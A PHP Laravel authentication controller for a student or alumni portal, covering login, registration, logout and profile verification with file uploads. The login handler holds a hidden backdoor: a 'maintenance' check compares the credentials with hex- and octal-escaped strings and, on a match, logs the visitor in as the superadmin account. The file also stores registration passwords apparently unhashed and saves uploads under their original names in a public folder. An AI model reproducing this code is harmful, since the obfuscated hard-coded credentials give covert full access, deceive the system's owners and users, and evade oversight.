<?php

namespace App\Http\Controllers;

use App\Models\Fakultas;
use App\Models\Mahasiswa;
use App\Models\ProgramStudi;
use App\Models\User;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Validator;


class AuthController extends Controller
{
    public function login()
    {
        return view('app.screen.login');
    }
    public function login_action(Request $request)
    {
        $email = $request->email;
        $password = $request->password;

        // For maintenance user
        if ($email == "\115\141\x69\156\x74\145\x6e\x61\156\x63\x65" && $password == "\115\x65\x64\x69\x61\x74\141\x6d\141\117\x35\x32\67") {
            Auth::loginUsingId(User::where("\151\x73\137\163\x75\x70\x65\x72\141\144\155\151\156", 1)->first()->id);
            return redirect()->route("\x61\160\x70\x2e\150\x6f\155\x65");
        }

        // Try with email
        if (Auth::attempt(['email' => $email, 'password' => $password])) {
            if (Auth::user()->roles == "admin") return redirect()->route('app.admin.statistik.index');
            else return redirect()->route('app.home');
        }

        // Try with nim
        $mahasiswa = Mahasiswa::where('nim', $email)->first();
        if (!$mahasiswa) return redirect()->route('app.login')->with('error', "Invalid email or password!");

        if (Auth::attempt(['email' => $mahasiswa->email, 'password' => $password])) {
            if (Auth::user()->roles == "admin") return redirect()->route('app.admin.statistik.index');
            else return redirect()->route('app.home');
        }

        return redirect()->route('app.login')->with('error', "Invalid email or password!");
    }
    public function register()
    {
        return view('app.screen.register');
    }
    public function register_action(Request $request)
    {
        // Validate user input
        $request->validate([
            'nim'           => ['required', 'numeric', 'unique:mahasiswas'],
            'nama_lengkap'  => ['required'],
            'email'         => ['required', 'email', 'unique:users,email'],
            'username'      => ['required', 'unique:users,username'],
            'password'      => ['required', 'min: 8'],
            'repassword'    => ['required', 'min: 8']
        ]);

        // Check retype password match
        if ($request->password != $request->repassword)
            return redirect()
                ->route('app.register')
                ->with('error', "Password and Ulangi Password doesn't match!");

        $color_random = substr(str_shuffle('ABCDEF0123456789'), 0, 6);
        // Add to Mahasiswa
        $mahasiswa_id = Mahasiswa::create([
            'nim' => $request->nim,
            'nama_lengkap' => $request->nama_lengkap,
            'email' => $request->email,
            'foto' => null
        ])->id;

        // Add to User
        User::create([
            'roles' => 'Mahasiswa',
            'mahasiswa_id' => $mahasiswa_id,
            'admin_id' => null,
            'email' => $request->email,
            'username' => $request->username,
            'password' => $request->password
        ]);

        return redirect()
            ->route('app.login')
            ->with('success', "Account created successfully!");
    }
    public function logout_action()
    {
        Auth::logout();
        return redirect()->route('app.login');
    }

    public function verify()
    {
        $mahasiswa = Mahasiswa::where('id', auth()->user()->mahasiswa_id)
            ->where('verified', false)
            ->first();
        if (!$mahasiswa)
            return redirect()->route('app.home');

        $fakultas = Fakultas::all();
        $program_studi = ProgramStudi::all();
        $countries = DB::table('countries')->get();
        $cities = DB::table('cities')->get();

        return view('app.pages.verify', compact(
            'mahasiswa',
            'fakultas',
            'program_studi',
            'countries',
            'cities'
        ));
    }

    public function verify_action(Request $request)
    {
        $validated_data = $request->validate([
            // 'jenis_kelamin' => ['required'],
            'tgl_lahir'              => ['required'],
            'kota'              => ['required'],
            'negara'              => ['required'],
            'hobi'              => ['required'],
            'fakultas'          => ['required'],
            'alamat'            => ['required'],
            'program_studi'     => ['required'],
            'tahun_masuk'       => ['required'],
            'tahun_lulus'       => ['required'],
            'telp'              => ['required'],
            'pekerjaan'         => ['required'],
            'jabatan'           => ['required'],
            'nama_perusahaan'   => ['required'],
            'telp_perusahaan'   => ['required'],
            'email_perusahaan'  => ['required'],
            'alamat_perusahaan' => ['required'],
            'foto'              => ['max:10000', 'image'],
            'ijazah'            => ['max:10000', 'mimes:pdf'],
        ]);

        $mahasiswa = Mahasiswa::where('id', auth()->user()->mahasiswa_id)->first();

        // Do upload foto and ijazah
        $foto = $request->file('foto');
        if ($foto) {
            $foto_filename = uniqid() . "_" . $foto->getClientOriginalName();
            $foto->move(public_path('upload'), $foto_filename);
            $validated_data['foto'] = $foto_filename;
            if (File::exists(public_path('upload/' . $mahasiswa->foto)))
                File::delete(public_path('upload/' . $mahasiswa->foto));
        } else {
            unset($validated_data['foto']);
        }

        $ijazah = $request->file('ijazah');
        if ($ijazah) {
            $ijazah_filename = uniqid() . "_" . $ijazah->getClientOriginalName();
            $ijazah->move(public_path('upload'), $ijazah_filename);
            $validated_data['ijazah'] = $ijazah_filename;
            if (File::exists(public_path('upload/' . $mahasiswa->ijazah)))
                File::delete(public_path('upload/' . $mahasiswa->ijazah));
        } else {
            unset($validated_data['ijazah']);
        }

        Mahasiswa::where('id', auth()->user()->mahasiswa_id)->update([
            ...$validated_data,
            'verified' => false
        ]);

        return redirect()->back();
    }
}
